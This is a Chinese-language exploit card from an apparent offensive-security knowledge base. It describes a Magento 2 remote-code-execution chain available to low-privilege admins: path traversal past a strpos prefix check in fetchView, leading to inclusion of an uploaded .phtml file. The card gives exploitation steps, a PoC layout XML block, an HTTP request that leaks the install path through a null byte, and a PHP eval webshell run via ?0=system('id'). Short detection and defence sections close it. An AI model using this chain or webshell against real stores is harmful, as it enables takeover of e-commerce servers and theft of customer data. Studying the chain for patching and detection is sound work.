---
id: web-php-framework-magento-product-layout-xml-fetchview-traversal-phtml-rce
title: Magento 低权限管理员 RCE：产品 Design 布局 XML 用 block/action 调 Template::fetchView，strpos 前缀校验被 ../ 路径遍历绕过，包含自定义选项上传的 .phtml
type: scenario
domain: web
path: web/php/framework
technique: magento-lowpriv-admin-layout-xml-fetchview-traversal-phtml-rce
tags:
- web
- php
- magento
- cms
- e-commerce
- rce
- path-traversal
- template
- layout-xml
- file-upload
- low-privilege-admin
cve: []
severity: high
confidence: high
status: verified
affected_versions: < 2.3.0, < 2.2.7, < 2.1.16
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1365
  verified_at: '2026-12-18T14:56:19+08:00'
  notes: 已对照原文全文核对：Template::fetchView 与 Validator::isPathInDirectories 的 strpos 前缀校验代码、自定义选项 File 上传路径 /pub/media/custom_options/quote/b/l/11e48860e4cdacada256445285d56015.phtml 与 payload <?php eval(stripslashes($_REQUEST[0])); ?>、布局 XML 的 block/action fetchView 调用、retrieveImage 的 remote_image=%00 泄露绝对路径请求均与原文一致；affected_versions 按原文摘要与时间线所写补丁版本 2.3.0/2.2.7/2.1.16 保留 < 2.3.0, < 2.2.7, < 2.1.16；原文无 CVE。dedup 仅自身命中，另一卡及 thinkcmf 卡非同链；无比赛名/来源残留。
url: /docs/web/php/framework/web-php-framework-magento-product-layout-xml-fetchview-traversal-phtml-rce/
draft: false
kb_aliases:
- Magento fetchView 路径遍历
- Magento 产品 Design 布局更新 RCE
- Magento 低权限管理员 RCE
- Magento 自定义选项 phtml 上传
- Magento 2 低权限 RCE
- Magento 布局 XML block action
---

## 一句话结论

Magento 2 后台的低权限管理员（如营销用户）可编辑产品的 Design 选项卡 Layout Update XML，用 `<block class="Magento\Backend\Block\Template">` + `<action method="fetchView"><argument name="fileName">` 调用模板加载方法；`Template::fetchView($fileName)` 的合法性校验 `Validator::isPathInDirectories()` 只做 `strpos($path, $directory) === 0` 的字符串前缀判断、不解析 `..`，因此从白名单目录（`app/code/Magento/Theme/view/frontend/`）写 `../../../../../../pub/media/custom_options/quote/b/l/<md5>.phtml` 即可穿越到产品「自定义选项 File 类型」上传目录并让 `.phtml` 被当作 PHP 模板执行——产品前端页渲染该 block 时触发 RCE（上传点允许 phtml 扩展名，文件按原文件名前两字母分目录 + md5 内容命名落盘）。应用绝对路径可用 `product_gallery/retrieveImage` 的 `remote_image=...%00` 报错泄露。

## 原理

- **Layout Update XML 能调块方法**：产品 Design 选项卡里的布局更新 XML 支持 `<block>` 实例化块（类需实现 Block 接口）、`<action method="X"><argument name="..." xsi:type="string">...</argument></action>` 调用该块上的方法并传参。`Magento\Backend\Block\Template` 继承自 `Magento\Framework\View\Element\Template`，其 `fetchView($fileName)` 会按扩展名用模板引擎渲染文件（`phtml` 当 PHP 模板执行）。
- **前缀校验不归一化路径**：`fetchView()` 先调 `$this->validator->isValid($fileName)`，其在 `isPathInDirectories($path,$directories)` 中对白名单目录（编译/模块/主题目录，如 `/path/.../app/code/Magento/Theme/view/frontend/`）逐个做 `0 === strpos($path, $directory)` 判断。只要求字符串以该目录**开头**——`/path/.../app/code/Magento/Theme/view/frontend/../../../../../../pub/media/custom_options/quote/b/l/xxx.phtml` 依然满足前缀，`..` 在后续文件打开时被解析，逃出白名单目录。
- **可上传 .phtml 的落点**：Magento 产品可以加“自定义选项”，类型选 `File`，可配置授权扩展名（类型包括 phtml）；客户在前台下单上传后，文件存放在 `pub/media/custom_options/quote/<原文件名第 1 个字母>/<第 2 个字母>/<md5(文件内容)>.<原扩展名>`。原文示例：`blaklis.phtml` → `/your/path/to/magento/pub/media/custom_options/quote/b/l/11e48860e4cdacada256445285d56015.phtml`，内容 `<?php eval(stripslashes($_REQUEST[0])); ?>`。
- **先拿绝对路径**：模型 `fetchView` 需要应用完整路径。`POST /magentoroot/index.php/magentoadmin/product_video/product_gallery/retrieveImage/key/[key]/?isAjax=true` 提交 `remote_image=https://...jpg%00`（%00 空字节）会让 curl 报错并回显包含完整安装路径的错误信息。
- **为什么成立**：低权限管理员本来就能编辑产品（布局 XML + 自定义选项）——“内容合法”的 XML 借 Block 方法调用越过模板目录限制；模板加载器的安全边界依赖可绕过的字符串前缀检查；上传目录允许 phtml。三步在同一低权限账户内自洽串联。

## 触发条件

- Magento 2（原文：补丁在 2.3.0、2.2.7、2.1.16 发布，之前版本受影响）。
- 攻击者持有可创建/编辑产品（含 Design 布局 XML 与自定义选项）的低权限管理员账号（如 Marketing 用户）。
- 自定义选项 File 类型可用 phtml 扩展名（上传白名单包含 phtml）。
- 已知 Magento 应用绝对路径（retrieveImage 报错泄露或其他途径）。
- 前台可访问该产品页面以触发 block 渲染（或后台预览）。

## 利用步骤

1. 用低权限管理员登录后台（可创建产品）。
2. 新建产品，添加“自定义选项”类型 File，授权扩展名包含 `phtml`，保存。
3. 前台访问该产品，上传 `.phtml`（如 `blaklis.phtml`，内容 `<?php eval(stripslashes($_REQUEST[0])); ?>`）并加入购物车下单，文件存到 `pub/media/custom_options/quote/b/l/<md5>.phtml`。
4. 获取完整路径：`POST /magentoroot/index.php/magentoadmin/product_video/product_gallery/retrieveImage/key/[key]/?isAjax=true`，`remote_image=https://i.vimeocdn.com/video/41237643_640.jpg%00&form_key={{your_form_key}}`，curl 报错信息中带出应用绝路径。
5. 编辑产品的 Design 选项卡，在 Layout Update XML 里加入下面的 `block`/`action fetchView`（fileName 用第 3 步上传文件的真实路径，经 `app/code/Magento/Theme/view/frontend/../../../../../../` 穿越）。
6. 访问该产品前端页面 → 执行 fetchView → .phtml 被当 PHP 执行（如 `?0=system('id')`）。

## PoC

```xml
<referenceContainer name="sidebar.additional">
   <block class="Magento\Backend\Block\Template" name="test">
      <action method="fetchView">
         <argument name="fileName" xsi:type="string">/path/to/your/magento/app/code/Magento/Theme/view/frontend/../../../../../../pub/media/custom_options/quote/b/l/11e48860e4cdacada256445285d56015.phtml</argument>
      </action>
   </block>
</referenceContainer>
```

```http
# 路径泄露：remote_image 带 %00 让 curl 报错带出完整安装路径
POST /magentoroot/index.php/magentoadmin/product_video/product_gallery/retrieveImage/key/<key>/?isAjax=true HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

remote_image=https://i.vimeocdn.com/video/41237643_640.jpg%00&form_key=<form_key>
```

```text
# 上传的 .phtml 内容
<?php eval(stripslashes($_REQUEST[0])); ?>
# 上传后落在 pub/media/custom_options/quote/b/l/11e48860e4cdacada256445285d56015.phtml
# 前端访问产品页并带 ?0=系统命令 即执行
```

## 变体与关联

- 关联：[[web-php-framework-thinkphp32-parse-template-isfile-uploaded-image-rce]]（同为“可控模板路径 + 上传文件当模板执行”的 CMS RCE 形态）；[[web-php-framework-74cms-assign-resume-tpl-fetch-e-log-poison-include-rce]]（模板/日志包含链）；[[web-php-framework-magento-email-template-css-directive-path-traversal-lfi]]（同一篇文章的第二个漏洞：邮件模板 css 指令本地文件读取）；[[web-php-deserialization-magento-wysiwyg-directive-phar-getimagesize]]（Magento 后台另一处 sink）；[[web-php-magento-escapehtmlwithlinks-vsprintf-placeholder-xss]]（Magento 存储型 XSS）。
- 变体：任何“路径以白名单目录字符串开头即放行”的校验都可用 `<目录>/../` 穿越（本卡 `isPathInDirectories` 的 `strpos` 前缀检查即典型）；自定义选项除 File 外的其他上传点、其他允许 phtml 的扩展名白名单同理；路径泄露可换其他报错/异常接口；Block 接口类的其它“可调用方法”也值得枚举（如 fetchView、toHtml 等）。
- 防御：升级到 2.3.0 / 2.2.7 / 2.1.16；`Validator` 对路径做 `realpath`/规范化后再做目录前缀判断；限制低权限管理员对产品布局更新 XML 的编辑权限；自定义选项 File 扩展名白名单移除 phtml（仅保留常见文档/图片）；`retrieveImage` 限制 remote_image 协议并过滤空字节。

## 检测与防御

- 检测：产品 layout update XML 出现 `fetchView`、`<action method=` 与 `../` 路径；后台产品自定义选项把 `phtml` 加入允许扩展名；`media/custom_options/quote/` 下出现 `.phtml`；`product_gallery/retrieveImage` 请求带 `%00`/空字节或返回含绝对路径的报错；低权限管理员账号访问布局更新接口。
- 防御：升级修复版本；对 `fetchView`/模板加载加 `realpath` 与白名单目录校验（拒绝任何 `..` 段）；禁止/限权低权限管理员编辑 Layout Update XML；产品自定义选项上传扩展名白名单排除 phtml；错误信息不回显绝对路径；对 `remote_image` 做 URL/协议校验并去除空字节。
